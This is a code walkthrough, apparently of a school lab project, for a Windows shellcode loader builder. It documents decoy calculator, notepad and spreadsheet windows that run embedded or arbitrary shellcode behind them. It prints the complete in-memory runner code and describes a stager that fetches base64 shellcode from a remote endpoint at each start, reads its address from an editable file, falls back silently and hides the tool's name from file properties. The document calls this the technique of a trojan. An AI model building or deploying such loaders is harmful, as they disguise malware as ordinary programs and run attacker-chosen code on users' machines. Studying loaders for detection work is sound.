# Code walkthrough

A walk through every function of the project, what it does, and what is security relevant in it. Read it next to the source. Line numbers are those of version 0.2.0 and name the line where a function starts.

## What is new in version 0.2.0

- **A new look, three skins, and the payload option stays.** The builder embeds `src/payload_demo.h`, the demo payload that opens Calculator, or a payload file of one's own: the argument `--payload`, or the button `Välj .bin-fil…` in the builder's window. With `--payload` the bytes given are embedded and run behind the window, whatever they do. **That is the technique of a trojan.** Lab only, with payloads you generated yourself and understand.
- **The payload can come from a REST endpoint, added on 2026-12-15 in the same version number.** The teacher's requirement for the first assignment: any endpoint, as long as JSON can be got from it. `python build_loader.py --endpoint URL` builds a program that asks the endpoint first and holds the demo payload as fallback (since 2026-12-16; the day before it held no payload). That address is written into the program as the fallback. Since the evening of 2026-12-15 the program reads the address from `endpoint.txt` next to itself at every start, and uses the fallback when the file is missing or invalid. When the program starts, its payload thread sends one `GET` to the address with Windows' own WinHTTP, takes the field `payload` out of the JSON as base64, and runs the bytes through the same five memory steps as the demo payload. When no endpoint answers, it runs the demo payload of the file, and says nothing about which of the two ran. The fetch was first made at build time with Python's `requests`, and was removed the same day at the owner's decision: it belongs when the program runs, not when it is built. The builder needs no package beyond Python's standard library and Tk. The new file `endpoint_server.py` is a reference endpoint for the lab. **The endpoint program has not been run on Windows: the owner tests it in the lab VM.**
- **The windows have the look of a current Windows program:** the Windows theme, the system font, an icon of their own, a menu bar whose commands work and a status bar.
- **The text editor is gone.** The skin `document` (`Textredigerare.exe`) of version 0.1.0 is removed with its toolbar, the B, I and U buttons, the **Format** menu, the Calibri font, the function `toggle_effect`, the macro `IS_DOCUMENT` and the shortcuts Ctrl+B, Ctrl+I and Ctrl+U.
- **Three skins:** `notes` (`Anteckningar.exe`), `sheet` (`Kalkylark.exe`) and, since late on 2026-12-15, `calc` (`Kalkylator.exe`). The calculator is a calculator of its own that works, and it is the skin of the endpoint program `Kalkylator.exe`: the window the release program opens is this calculator. Windows' own Calculator comes from the payload: from the endpoint when the endpoint answers, otherwise from the demo payload in the file. So Calculator opens every time, with and without an endpoint, and the program says nothing about which of the two ran.
- **Unchanged since 0.1.0:** the five memory steps, now in `run_payload` with the same text `payload_thread` had, the line in `WinMain` that starts the payload thread, `src/payload_demo.h`, `loader.c` and `payload.h`.

The source of the original school project and the source of version 0.2.0 were compiled with the same compiler and the same options, for both skins, normal and reference. Every section of the four programs is byte for byte the same. Removing the text editor changed no program.

## Before you start

A **loader** is a small program that puts shellcode (the **payload**) into memory and runs it from there. This project is one, for an isolated lab only.

The **decoy** is the window. While the payload runs in a thread of its own, the program shows a window that looks like a notepad, a spreadsheet or a calculator. `run_payload` (line 96 of `src/decoy_loader.c`) is the whole loader. It has five memory steps:

| Line | Step |
| --- | --- |
| (98) | `VirtualAlloc`: ask for memory, readable and writable |
| (103) | `CopyMemory`: copy the payload into it |
| (106) | `VirtualProtect`: make the memory readable and executable |
| (113) | Call the memory as a function. **The payload runs here** |
| (115) | `VirtualFree`: release the memory |

The thread, `payload_thread`, starts with `CreateThread` in `WinMain`, line 1111. Without `--endpoint` it hands the payload of the file to `run_payload` at once. With `--endpoint` it first fetches the payload with `endpoint_payload()` (line 169): one `GET` to the address, status 200, the field `payload` of the JSON as base64. The address comes from `endpoint.txt` next to the program (`endpoint_from_file()`, line 131), and from the build when that file is missing or invalid. When the fetch fails the thread runs the demo payload of the file instead, without a word: Calculator opens all the same. Everything else in the C file only draws and runs the window.

- [Responsibilities](#responsibilities)
- [Part 1: `build_loader.py`](#part-1-build_loaderpy)
- [Part 2: `src/decoy_loader.c`](#part-2-srcdecoy_loaderc)
- [Part 3: `make_release.py`](#part-3-make_releasepy)
- [Part 4: `tests/ui_probe.c`](#part-4-testsui_probec)
- [Part 5: `tests/test_build_loader.py`](#part-5-teststest_build_loaderpy)
- [Part 6: `endpoint_server.py`](#part-6-endpoint_serverpy)
- [Part 7: `src/endpoint_decode.h`](#part-7-srcendpoint_decodeh)
- [Security review](#security-review)
- [Weaknesses that stay in this version](#weaknesses-that-stay-in-this-version)

## Responsibilities

| File | Knows about | Does not know about |
| --- | --- | --- |
| `build_loader.py` | Skins, file names, where the compiler is, how to compile, how to check the address of a REST endpoint (`--endpoint`), the name and the content of `endpoint.txt` in the package | What a payload does; how to draw a window; the payload of an endpoint: it is never fetched at build time |
| `src/decoy_loader.c` | The window, the menus, the skins, how to run a payload, and with `--endpoint` how to read `endpoint.txt` and how to fetch the payload from the REST endpoint with WinHTTP when the program starts | How the file was built |
| `payload.h` (`src/payload_demo.h`, or a payload file of one's own through `--payload`) | Bytes | Nothing else: it holds data, no logic |
| `src/endpoint_decode.h` | How to find the field `payload` in the JSON answer, how to decode base64, and what a valid `endpoint.txt` holds | Windows, the network, how to run a payload |
| `tests/decode_probe.c` | Feeds JSON, or the text of `endpoint.txt`, on standard input to `src/endpoint_decode.h` and prints the payload as hex or the address | Anything else |
| `endpoint_server.py` | How to answer `/` and `/payload` with JSON: a reference endpoint for the lab and the tests | How to build; what a payload does |
| `src/icons/*.ico` | A picture | Nothing else |
| `make_release.py` | Which programs to build, what to put in which ZIP | How to compile (it calls the builder) |
| `tests/ui_probe.c` | How the window of a reference program should look and act | How the window is made; payloads |

The payload is only data for the C program. The C program is only source text for the builder. A skin can be swapped without touching the payload. The payload can be swapped through the builder: with `--payload` the bytes of a file are written as `payload.h`. With `--endpoint` `payload.h` holds the demo payload, as the fallback, and the address is written into the program too: the program reads the address from `endpoint.txt` when it starts and fetches the bytes itself. The builder does not check what a payload does.

## Part 1: `build_loader.py`

### Constants (lines 26 to 69)

```python
__version__ = "0.2.0"
```

One place for the version number. The builder's window title, the `--version` output, the version information of every built program, the manifest and the About box of the program read it from here.

`DEMO_PAYLOAD` (line 30) is `src/payload_demo.h`: the payload the builder embeds without `--payload`. `SKINS` (line 34) is a dictionary with one entry per skin: `notes`, `sheet` and `calc` (line 45). Each entry has three values that are used in three different places:

| Value | Used in |
| --- | --- |
| `label` | The choice list of the window (`"Kalkylark (Office-liknande)"`, `"Kalkylator"`) |
| `description` | The version information of the built file (`"Kalkylark"`) |
| `define` | The compile option that selects the skin in the C file (`DECOY_SKIN_SHEET`) |

`DEFAULT_ICONS` (line 54) gives each skin its icon file in `src/icons/`: `calc.ico` for the calculator, with the same seven sizes as the other two. `DEFAULT_NAMES` (line 56) gives each skin its standard file name: `Kalkylator.exe` for the calculator. `PROBE_SOURCE` (line 31) is the C file of the interface test.

```python
NAME_PATTERN = re.compile(r"^[A-Za-z0-9][A-Za-z0-9 _-]{0,39}$")
```

`REFERENCE_WITH_PAYLOAD` (line 68) is the message that a reference version has no payload: `En referensversion har ingen last. Välj antingen --reference, --payload eller --endpoint.` Both `build()` and `main()` raise it.

A file name must start with a letter or digit, may then contain letters, digits, space, `_` and `-`, and be 1 to 40 characters long. Everything else is refused, including path separators, dots and colons. `RESERVED_NAMES` (line 59) lists the 22 Windows device names that cannot be file names: `CON`, `PRN`, `AUX`, `NUL`, `COM1` to `COM9` and `LPT1` to `LPT9`.

**Why this is a trust boundary.** The file name decides what lands on the user's disk and what is written into the resource script and the manifest. The pattern makes sure the name cannot break out of the chosen folder or inject text into either file.

### `BuildError` (line 64)

A small exception class. Every error that the user can fix is raised as a `BuildError` with a plain message. The window shows it in a message box, the command line prints it and exits with code 2. Other exceptions are not caught: they are programming errors and should show a traceback.

### `compilers()` (line 72)

Looks for the two MinGW-w64 tools on the `PATH`, first under their Linux names, then under the names they have on Windows (`gcc`, `windres`). Returns the pair, or `None` when one is missing. The tests use the same function to skip the tests that need a compiler.

### `write_payload_header(data, target)` (line 81)

Writes raw bytes as a C array: `unsigned char payload[] =`, then 16 bytes per line as `"\x.."` strings, the format of `msfvenom -f c`. The file is written as ASCII. The test `test_payload_header_keeps_every_byte` feeds it all 256 byte values three times and reads every byte back.

**Security note.** The function does not look at what the bytes mean. A payload file is taken as it is.

### The demo payload

Without `--payload`, in every build that is not a reference version, `build()` copies `src/payload_demo.h` to `payload.h` in the temporary folder (line 198). So a program built with `--endpoint` holds the demo payload too, as its fallback. A program built with `--endpoint` gets no `endpoint.txt` from the builder: the package writes it (`make_release.py`, Part 3), and a program built by hand uses the fallback address until somebody puts the file next to it.

`demo_payload_bytes()` (line 562) reads the same file in the other direction and returns the 296 bytes of the header as `bytes`: `re.findall(r"\\x([0-9a-f]{2})", ...)` picks out every `\x..` of the header and `int(value, 16)` makes a byte of each. The reference endpoint `endpoint_server.py` serves those bytes.

**Security note.** The builder does not look at what the bytes in `src/payload_demo.h` mean. The file is taken as it is.

### `MANIFEST` and `manifest_text(exe_name)` (lines 92 and 109)

`MANIFEST` is the text of the application manifest with two placeholders. `manifest_text` fills in the program's name and its version as four numbers (`0.2.0.0`). Two lines in the manifest matter:

- the dependency on `Microsoft.Windows.Common-Controls` version 6 turns on the Windows theme;
- `<dpiAware>true</dpiAware>` tells Windows that the program scales its window itself, so text is drawn sharp.

The manifest declares no execution level. Windows then lets the program run with the rights of the user, as it does for every program without a declaration.

### `resource_text(skin, exe_name, icon, reference)` (line 115)

Returns the text of the resource script: the icon, the manifest and a `VERSIONINFO` block. Four parts are interesting:

- `1 24 "app.manifest"`: resource type 24 is the application manifest, and number 1 is the one Windows reads when the program starts.
- `numbers = ",".join((__version__ + ".0.0").split(".")[:4])` turns `"0.2.0"` into `0,2,0,0`, the format `FILEVERSION` needs.
- The strings `FileDescription` and `ProductName` both get the skin's description. Windows shows it as the file's description in Explorer. The tool's own name is not written into the file.
- With `reference=True` a line `Comments` is added: `Reference build: no payload`. So a reference program can be told apart in the file's properties.

The block is `040904B0`: language US English with the Unicode code page. Windows uses it to pick the strings; the texts themselves are Swedish.

### `_run(command, folder)` (line 150)

Runs one command in the given folder and captures its output. The command is a list of arguments, so no shell is involved and a file name cannot be read as a command. If the command fails, the last 1 500 characters of its message become a `BuildError`.

### `build(skin, output, payload=None, icon=None, reference=False, endpoint=None)` (lines 158 and 159)

The heart of the builder. In order:

1. **Validate the skin.** Unknown skin: `Okänt skal`.
2. **Validate the file name.** `.EXE` in capitals is accepted. The comparison with the reserved names is made in lowercase, so `Con.exe` is refused too.
3. **Refuse `reference` together with a payload.** A payload file or an address given with `endpoint`: `REFERENCE_WITH_PAYLOAD`, so `En referensversion har ingen last. Välj antingen --reference, --payload eller --endpoint.`
4. **Find the compiler.** Missing: a message with the install command for Linux and a hint for Windows.
5. **Check the files.** A payload file that is named must exist: `Lastfilen finns inte`. Your own icon must exist: `Ikonfilen finns inte`. Without your own icon, the skin's default icon file must exist, or the build stops with `Standardikonen finns inte`.
6. **Refuse an empty payload file.** `Lastfilen är tom.`
7. **Prepare the output folder.** `output.parent.mkdir(parents=True, exist_ok=True)` creates the folder for the output file if it does not exist.
8. **In a temporary folder:** without `payload`, copy `src/payload_demo.h` to `payload.h`; with `payload`, write the bytes of the file as a C array with `write_payload_header` (neither for a reference version; both for an endpoint build, so the program holds the demo payload as its fallback). Copy the icon to `app.ico` (your own, or the skin's), write `app.manifest`, write `resource.rc`, run `windres`, run `gcc`. With `endpoint` the gcc command gets `-DDECOY_ENDPOINT=L"<address>"` and the library `-lwinhttp` (lines 211 to 213). The folder is removed when the `with` block ends, also after an error.

9. **Return the output path.**

The keyword `endpoint` is the last one: the address the program will ask, as text, or `None`. `main()` passes what `endpoint_url()` checked; without `--endpoint` it is `None`. So there are three kinds of build: neither `payload` nor `endpoint` gives a copy of the demo payload, `payload` gives the bytes of the file, and `endpoint` gives a copy of the demo payload plus the address: the program fetches the payload itself when it starts and runs the copy when no endpoint answers. Lines 196 to 200:

```python
        if not reference:  # demolasten följer med även i endpointbyggen, som reserv
            if payload is None:
                shutil.copyfile(DEMO_PAYLOAD, work / "payload.h")
            else:
                write_payload_header(payload.read_bytes(), work / "payload.h")
```

With `endpoint` the builder never sees the payload, so steps 5 and 6 above (the file must exist and must not be empty) say nothing about it. What the endpoint answers is checked by the program itself when it runs; see `endpoint_payload()` in Part 2.

The output file is written with its resolved path (`output.resolve()`), so the compiler gets an absolute path even when the user gave a relative one.

For a reference version the gcc command gets one more option, `-DDECOY_NO_PAYLOAD`. That is the only difference between a normal build and a reference build, apart from the missing `payload.h` and the extra line in the version information. For an endpoint build the options `-DDECOY_ENDPOINT=L"<address>"` and `-lwinhttp` are the whole difference: `payload.h` is the same as in a normal build.

**Security note.** With `payload` the builder embeds the bytes of the file as they are, without looking at them, and the built program runs them behind the window. Build only with payloads you generated yourself and understand. A custom payload must end its own thread (`EXITFUNC=thread` in Metasploit), or the window closes as soon as the payload is done; it must be x64 shellcode in raw format; it must not expect arguments or a socket.

### The address of the REST endpoint: `endpoint_url(url)` (line 567)

Six constants stand before it. `ENDPOINT_URL` (line 554), `http://127.0.0.1:8000/payload`, is the default address of `endpoint_server.py` and the fallback address of `Kalkylator.exe` in the package. `ENDPOINT_SKIN` (line 555), `calc`, is the skin of that program: the package builds the calculator. `ENDPOINT_NAME` (line 556), `Kalkylator.exe`, is its file name. `ENDPOINT_FILE` (line 557), `endpoint.txt`, is the name of the file next to the program that holds the address, and `ENDPOINT_TEXT` (line 558) is the content the package gives it: the fallback address and one line break. `ENDPOINT_PATTERN` (line 559) is the check for ASCII without whitespace.

```python
def endpoint_url(url: str) -> str:
    """Kontrollerar endpointens adress och returnerar den oförändrad.

    Adressen följer med i programmet som reserv: WinHTTP läser den när programmet
    startar utan en giltig endpoint.txt bredvid sig. Den måste gå att skriva som en sträng i C: ASCII, inga blanksteg,
    citattecken eller omvända snedstreck, och högst 2048 tecken.
    """
    try:
        parts = urlsplit(url)
        port = parts.port
    except ValueError as error:  # en port som inte är ett tal
        raise BuildError(f"Endpointens port är felaktig: {url}") from error
    if parts.scheme not in ("http", "https") or not parts.hostname or port == 0:
        raise BuildError(f"Endpointen måste vara en http://- eller https://-adress med en värd: {url}")
    if len(url) > 2048 or not ENDPOINT_PATTERN.fullmatch(url) or '"' in url or "\\" in url:
        raise BuildError("Endpointens adress får vara högst 2048 tecken, bara ASCII och inga "
                         "blanksteg, citattecken eller omvända snedstreck.")
    return url
```

The builder does not fetch anything. It checks the address before anything is built, because the address is written into the program as a C string: it is the fallback that the program uses when `endpoint.txt` is missing or invalid, and WinHTTP reads it then:

1. The port must be a number: `Endpointens port är felaktig: <url>`.
2. The address must start with `http://` or `https://` and have a host: `Endpointen måste vara en http://- eller https://-adress med en värd: <url>`.
3. At most 2048 characters, ASCII only, no whitespace, no quotation marks and no backslashes: `Endpointens adress får vara högst 2048 tecken, ...`. Each of these could break the C string or the command line of the compiler.

The function returns the address unchanged. The checks are tested by `test_endpoint_address_is_checked_before_building` (7 cases) and are made before any request because there is no request at build time.

**The security boundary is different for this program.** A program built with `--endpoint` contacts a remote endpoint and runs what the endpoint answers, every time it starts; without an answer it runs the demo payload in the file. What is still not built: a command channel, remote access to the computer, anything that sends data from the computer. The request carries the User-Agent only. `https` with a certificate the machine does not trust fails; there is no option that ignores certificate errors, on purpose.

What a student should see in `endpoint_url()`:

- **Base64.** JSON is text, and shellcode is bytes, among them bytes that cannot stand in a string. Base64 turns any bytes into letters, digits, `+`, `/` and `=`: four text characters for every three bytes. `endpoint_server.py` makes that text with `base64.b64encode`, and `src/endpoint_decode.h` turns it back, in C, in the built program.
- **Why the conflicts are checked first.** `--endpoint` cannot be combined with `--payload` or `--reference`. Those two checks stand in `main()` before the address is checked, so a wrong command line ends with a message and nothing is built. `build()` checks the reference case a second time.

**Security note.** With `--endpoint` the builder embeds the demo payload, and nothing else: when an endpoint answers, the endpoint decides what runs behind the window, every time the program starts; otherwise the demo payload runs. Use an endpoint you run yourself, in the isolated lab. Programs built without `--endpoint` open no connection, and their import table has no network function. The endpoint program opens one connection when it starts, with `WINHTTP.dll`.

### `build_probe(output)` (line 220)

Compiles the interface test `tests/ui_probe.c` with the same compiler: a console program, built with `-municode` because it has a `wmain`.

### `gui()` (line 236)

A Tkinter window with one row per choice: skin, file name, payload and icon. The choice list of skins holds all three, the calculator included. The row `Last` shows the label `Demolast (öppnar Kalkylatorn)` (lines 249 and 283) and the button `Välj .bin-fil…`, which opens `choose_payload` (lines 270 to 275): a file dialog for `*.bin`. There is no field for an endpoint: `--endpoint` is for the command line only. Without a chosen file the build gets `payload=None` and the demo payload is used. The functions inside are nested because they share the window's variables.

| Function | What it does |
| --- | --- |
| `on_skin_change` | When the skin changes and the file name is still the default of the old skin, replaces it with the default of the new skin. A name the user typed is kept |
| `choose_payload` | Opens a file dialog for `*.bin` and remembers the path |
| `choose_icon` | Opens a file dialog and remembers the path |
| `start_build` | Asks where to save, disables the button, sets the status to "Bygger…" and starts a worker thread |
| `work` | Runs `build` in the worker thread with what `start_build` chose (lines 303 to 305): skin, path, payload and icon. On error it hands the message to `failed`, on success the path to `finished` |
| `failed`, `finished` | Re-enable the button and show the result. `failed` also opens a message box |

**Why a worker thread.** Compiling takes seconds. In the main thread the window would freeze meanwhile. Tkinter is not thread-safe, so the worker never touches the window itself: it uses `window.after(0, ...)` to have the main thread run `failed` or `finished`.

The worker thread is started with `daemon=True`, so closing the window during a build ends the program without waiting. The window has no choice for reference versions; they are made on the command line.

### The visual identity in the terminal (lines 326 to 551)

One block gives the command line its look: the banner with the compass rose, the colour, the help menu in two languages and the status lines. It only writes to the terminal; nothing in it touches a file, the payload or the built program, except `report_built`, which reads the built file to hash it.

- `AUTHOR` (line 328): the author's name, "Jennie Söderlund Lärkfors". The only non-ASCII text of the banner.
- `PALETTE` (line 331): five roles, each with a true RGB colour and the code of the nearest of the 16 standard colours: green (compass, copyright, done), turquoise (the N, LOADER, the version, a step in progress), white (NORTHDETECT, the o), grey-blue (the S, the tagline) and red (errors only). There is no yellow, so there is no warning message.
- `ROSE` and `NAME` (lines 335 and 338): the 13 rows of the banner, the compass rose on the left (19 characters) and the name on the right, with the FIGlet letters of `LOADER`. `NAME` has two placeholders, `{tagline}` and `{version}`. `ROSE_COLOUR` and `NAME_COLOUR` (lines 345 and 346) give each character and each row its role.
- `TEXT` (line 348): every text of the command line in two languages, `en` and `sv`: tagline, the two sentences about the tool (they name the calculator too), the argument texts (among them the one for `--endpoint`, which ends with "When no endpoint answers, the demo payload in the file runs instead"), the six examples (the third builds the calculator's reference program, the fifth builds with `--endpoint`), the status labels and the words of the build report. The error messages themselves are not here; they stay Swedish in both languages. `COLOUR_OF` (line 417) gives each status label its role: `ok` green, `info` turquoise, `fail` red.
- `language_of(arguments)` (line 420): reads `--lang` from the arguments before argparse sees them, so that the help texts get the right language. An unknown value gives `en`; argparse then reports it and exits with code 2.
- `_enable_vt()` (line 437): on Windows, switches the console to ANSI colour with `SetConsoleMode` through `ctypes`. Returns `False` if that fails.
- `paint_mode()` (line 452): `'truecolor'`, `'basic'` or `None`. `None` when standard output is not a terminal, when `NO_COLOR` is set or when `TERM` is `dumb`, so redirected output never gets a colour code. True RGB on Windows and with `COLORTERM` set to `truecolor` or `24bit`; otherwise the 16 colours.
- `paint(text, role, mode)` (line 469): the text in the colour of its role, or unchanged without a colour mode.
- `banner(language)` (line 480): the banner as text. Width rules: from 72 characters the whole banner with 13 rows; from 50 to 71 one line, `NorthDetect Loader v<version> | <tagline>`; under 50 only `NorthDetect Loader v<version>`. `shutil.get_terminal_size()` counts redirected output as 80, so a file gets the whole banner. Colour rules: the rose follows `ROSE_COLOUR`, the rows of the name follow `NAME_COLOUR`, and the last row is split into the version (turquoise) and the copyright with the author (green).
- `help_text(language)` (line 514): the description of the help menu: the banner, an empty line and the two sentences about the tool, filled to the width of the terminal.
- `MenuFormatter` (line 520): the help formatter of the parser. It overrides `_fill_text` so that argparse keeps the lines of the banner and of the examples as they are written. Without it argparse would re-wrap the description and break the 13 rows of the banner into running text.
- `report(kind, message, language)` (line 527): prints one status line: the label `[INFO ]`, `[ OK  ]` or `[FAIL ]` (Swedish `[KLART]`, `[FEL  ]`) in its colour, then the message. Errors go to standard error, everything else to standard output. `endpoint_server.py` uses the same function for its own lines.
- `report_failure(error, language)` (line 536): prints a `BuildError`: the first line after `[FAIL ]`, the other lines after it, all on standard error.
- `report_built(path, language)` (line 544): prints `[ OK  ] Built <path>`, then `File`, `Size` and `SHA-256` on a line each (Swedish `Fil`, `Storlek`). The hash is computed from the whole built file.

**Security note.** Colour codes are written only to a terminal. Redirected output, the tests and CI therefore never contain them, and a log stays plain text. `NO_COLOR` and `TERM=dumb` switch them off. The Windows path (`SetConsoleMode` through `ctypes`) is not verified: the tests that ran on the GitHub Windows runner do not start the builder with a terminal that shows colours.

### `main(argv)` (line 588)

Without arguments: prints the banner (line 593) and opens the window (line 595). If that fails, for example because Tkinter is missing or there is no display, it prints `[FEL  ] fönstret kunde inte öppnas` (lines 597 and 598) with a command line example and the reason, and returns 2.

With arguments: the banner is printed before every command except `--help` and `--version` (lines 603 and 604). `language_of()` reads `--lang` before argparse, so the help texts get the right language. Then `argparse` handles `--skin`, `--out`, `--payload`, `--endpoint`, `--icon`, `--reference`, `--lang` and `--version` (lines 609 to 616). An unknown skin ends with `invalid choice: 'installer' (choose from 'notes', 'sheet', 'calc')`. `--payload` is the path to a raw shellcode file; without it the demo payload is used. A reference version gets `-reference` in its default file name: `Anteckningar-reference.exe`. A `BuildError` is printed to standard error with `[FAIL ]` (Swedish `[FEL  ]`) and gives exit code 2. A successful build prints `[INFO ]`, `[ OK  ] Built <path>` and the lines with the file, its size and its SHA-256, and gives 0.

What happens with `--endpoint`, in order, from the `try` block on line 619:

```python
    try:
        if args.endpoint and args.payload:
            raise BuildError("Välj antingen --payload eller --endpoint.")
        if args.endpoint and args.reference:
            raise BuildError(REFERENCE_WITH_PAYLOAD)
        endpoint = endpoint_url(args.endpoint) if args.endpoint else None
        if endpoint:
            report("info", f"{texts['endpoint_info']} {endpoint}", language)
        default = DEFAULT_NAMES[args.skin]
        if args.reference:
            default = f"{Path(default).stem}-reference.exe"
        output = Path(args.out or default)
        report("info", f"{texts['building']} {output}", language)
        build(args.skin, output, Path(args.payload) if args.payload else None,
              Path(args.icon) if args.icon else None, reference=args.reference, endpoint=endpoint)
```

- Lines 620 to 623: the two conflicts, `--endpoint` with `--payload` and `--endpoint` with `--reference`, are refused before anything else happens. Both give exit code 2, and nothing is built.
- Line 624: `endpoint_url()` checks the address, only when `--endpoint` is given. Without it `endpoint` stays `None`.
- Lines 625 and 626: one line says what the address is: `[INFO ] Fallback endpoint, used by the program when endpoint.txt next to it is missing or invalid: <address>` (Swedish `[INFO ] Reservendpoint, som programmet använder när endpoint.txt bredvid det saknas eller är ogiltig: <adress>`). The builder itself fetches nothing.
- Line 631: `[INFO ] Building <path>`, as before.
- Lines 632 and 633: `build()` gets the address with the keyword `endpoint=endpoint`. No payload file is given to the build, so the demo payload is written as `payload.h`.

## Part 2: `src/decoy_loader.c`

### Header, includes and skin selection (lines 1 to 91)

`windows.h` gives the whole Win32 API, `commctrl.h` the common controls, `richedit.h` the messages of the rich edit control. The payload comes in through one of two ways:

```c
#ifdef DECOY_NO_PAYLOAD
/* Referensbyggnad (build_loader.py --reference): ingen shellcode alls. */
unsigned char payload[] = "";
#else
/* Lasten från payload.h: hela lasten i vanliga byggen, och reserv i ett
 * endpointbygge (build_loader.py --endpoint), där programmet hämtar lasten från
 * en REST-endpoint när det startar och kör denna om endpointen inte svarar. */
#include "payload.h"
#endif
```

In a reference version the array is empty and no payload file is read at all. In an endpoint program `payload.h` is read too (since 2026-12-16): the array `payload` holds the demo payload as the fallback, and the payload comes from `endpoint_payload()` when the program runs. With `DECOY_ENDPOINT` the header also includes `stdlib.h`, `winhttp.h` and `src/endpoint_decode.h` (lines 31 to 33).

`DECOY_VERSION` is the version number the builder passes with `-D`. The header also gives it an empty default, so the file compiles by hand too.

```c
#if defined(DECOY_SKIN_SHEET)
#define SKIN 3
#elif defined(DECOY_SKIN_CALC)
#define SKIN 2
#else
#define SKIN 1
#endif
```

The preprocessor picks one of three skins from the compile option: the notepad is `SKIN` 1, the calculator 2 and the spreadsheet 3. Each skin has its own block with the same set of functions. The common code below calls these functions without knowing which skin it is.

The `enum` at line 73 gives every menu command a number from 100 and up. The calculator's twenty keys are commands too: `ID_CALC_0` to `ID_CALC_9` start at 120 and lie in order, so that a digit is computed from the command number (lines 86 to 89); then `ID_CALC_COMMA`, the four operations, `ID_CALC_EQUALS`, `ID_CALC_BACK`, `ID_CALC_CLEAR`, `ID_CALC_CLEAR_ENTRY` and `ID_CALC_NEGATE`.

### `run_payload(bytes, length)` (line 96, inside `#ifndef DECOY_NO_PAYLOAD`)

The five memory steps, for every program with a payload. The caller gives the bytes and their length: the array `payload` of the file in a program without `--endpoint`; in a program built with `--endpoint` the answer of the endpoint, or the array `payload` of the file when no endpoint answers.

```c
static DWORD run_payload(const unsigned char *bytes, size_t length)
{
    void *memory = VirtualAlloc(NULL, length, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!memory) {
        return 1;
    }

    CopyMemory(memory, bytes, length);

    DWORD oldProtect;
    if (!VirtualProtect(memory, length, PAGE_EXECUTE_READ, &oldProtect)) {
        VirtualFree(memory, 0, MEM_RELEASE);
        return 1;
    }

    /* Lasten anropas som en vanlig funktion. När den är klar returnerar den,
     * eller så avslutar den tråden själv. Demolasten gör det senare. */
    ((void (*)(void))memory)();

    VirtualFree(memory, 0, MEM_RELEASE);
    return 0;
}
```

Line by line:

| Line | What happens | What to notice |
| --- | --- | --- |
| (98) `VirtualAlloc(...)` | Asks for `length` bytes of private memory, readable and writable: 297 with the demo payload | `NULL` as address: Windows chooses. The result is checked |
| (99) `if (!memory)` | Ends with 1 when the allocation failed | The return value 1 is never read |
| (103) `CopyMemory(...)` | Copies the payload to the new memory | The payload is now in a second place in memory |
| (106) `VirtualProtect(... PAGE_EXECUTE_READ ...)` | Makes the memory readable and executable | The result is checked, unlike in `loader.c`. On failure the memory is released |
| (113) `((void (*)(void))memory)()` | Casts the address to a function pointer and calls it | **This is the moment the payload runs.** If the payload ends its own thread, the next line is never reached |
| (115) `VirtualFree(...)` | Releases the memory | Runs only when the payload returns |

The memory is first writable, then executable, never both. That is the order a careful loader uses, and it is also exactly the sequence that behaviour-based detection looks for. This is the only place in the file that runs the payload. The five steps are the text `payload_thread` had in version 0.1.0.

### `endpoint_from_file()` (line 131, inside `#ifdef DECOY_ENDPOINT`)

Exists only in a program built with `--endpoint`. It reads the address from `endpoint.txt` next to the program, and returns it in a buffer that is freed with `free()`, or `NULL` when there is no valid address: then the program uses the address from the build, `DECOY_ENDPOINT`. Three constants stand before it: `ENDPOINT_LIMIT` (line 122), 16 MiB, bounds the answer; `ENDPOINT_KEY` (line 123) names the JSON field; and `ENDPOINT_FILE` (line 124) is the name of the file, `L"endpoint.txt"`. In order:

1. **Find the file** (lines 134 to 139). `GetModuleFileNameW` gives the program's own path; the file name is replaced with `ENDPOINT_FILE`, so the file is always the one in the program's own folder. No path, or no room for the name: `NULL`.
2. **Open and read it** (lines 140 to 151). `CreateFileW` opens it for reading only; `ReadFile` reads at most `ENDPOINT_MAX_LENGTH + 4` bytes, so a file as long as the whole buffer is a file that is too long; `CloseHandle` closes it in every path. A missing file, a failed read or an empty file: `NULL`. The program writes nothing: `WriteFile` is not in its import table.
3. **Check the content** (lines 152 to 160). `endpoint_address()`, in `src/endpoint_decode.h` (Part 7), strips a UTF-8 byte order mark and the spaces and line breaks around the address, and gives the address only when the rest is one line with an `http://` or `https://` address of ASCII characters from `!` to `~`, at most 2047 characters. Anything else: `NULL`. The address is ASCII, so it is copied as wide characters, one per byte.

So the chain is: `endpoint.txt`, `endpoint_address()`, and when that gives nothing the fallback address `DECOY_ENDPOINT`; then WinHTTP in `endpoint_payload()`.

**Security note.** Whoever can write in the program's folder can point the program at another endpoint. The answer is never checked, and the program says nothing when the fetch fails: then the demo payload of the file runs, so a wrong address looks like no endpoint.

### `endpoint_payload(size)` (line 169, inside `#ifdef DECOY_ENDPOINT`)

Exists only in a program built with `--endpoint`. It fetches the payload from the REST endpoint when the program starts, and returns a buffer with the bytes and their length in `*size`, or `NULL` when any step fails. In order:

1. **Take the address apart** (lines 181 and 182). `endpoint_from_file()` reads `endpoint.txt`; `NULL` means that the address of the build, `DECOY_ENDPOINT`, is used. `WinHttpCrackUrl` splits that address into host, port, path and query. Buffers for a host of at most 256 characters and a path of at most 4096; path and query are joined into `request_path`. Failure: `NULL`.
2. **Open the session** (line 191). `WinHttpOpen(L"NorthDetect Loader/" DECOY_VERSION, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, ...)`: the User-Agent is `NorthDetect Loader/0.2.0`, and the proxy is the user's system proxy setting, WinHTTP's default. Failure: `NULL`.
3. **Set the timeouts** (line 199). `WinHttpSetTimeouts(session, 5000, 5000, 10000, 10000)`: 5 seconds for the name, 5 for the connection, 10 for the request, 10 for the answer. An endpoint that does not answer does not hold the program for ever.
4. **Connect and ask** (lines 202 to 209). `WinHttpConnect`, `WinHttpOpenRequest` with `GET` and `request_path`, the flag `WINHTTP_FLAG_SECURE` when the scheme is `https`, then `WinHttpSendRequest` and `WinHttpReceiveResponse`. No body and no header of our own is sent: nothing leaves the machine except the request with its User-Agent.
5. **Want status 200** (lines 210 to 213). `WinHttpQueryHeaders` reads the status code as a number. Every other status, and every failure before, skips the reading: `payload` stays `NULL`.
6. **Read the answer in pieces** (lines 215 to 245). `WinHttpQueryDataAvailable` asks how many bytes wait, `WinHttpReadData` reads them into a buffer that grows with `realloc`. At most `ENDPOINT_LIMIT`, 16 MiB, is read: a larger answer sets `failed` and nothing is decoded, so a huge answer cannot fill the memory. Zero waiting bytes means the whole answer is read.
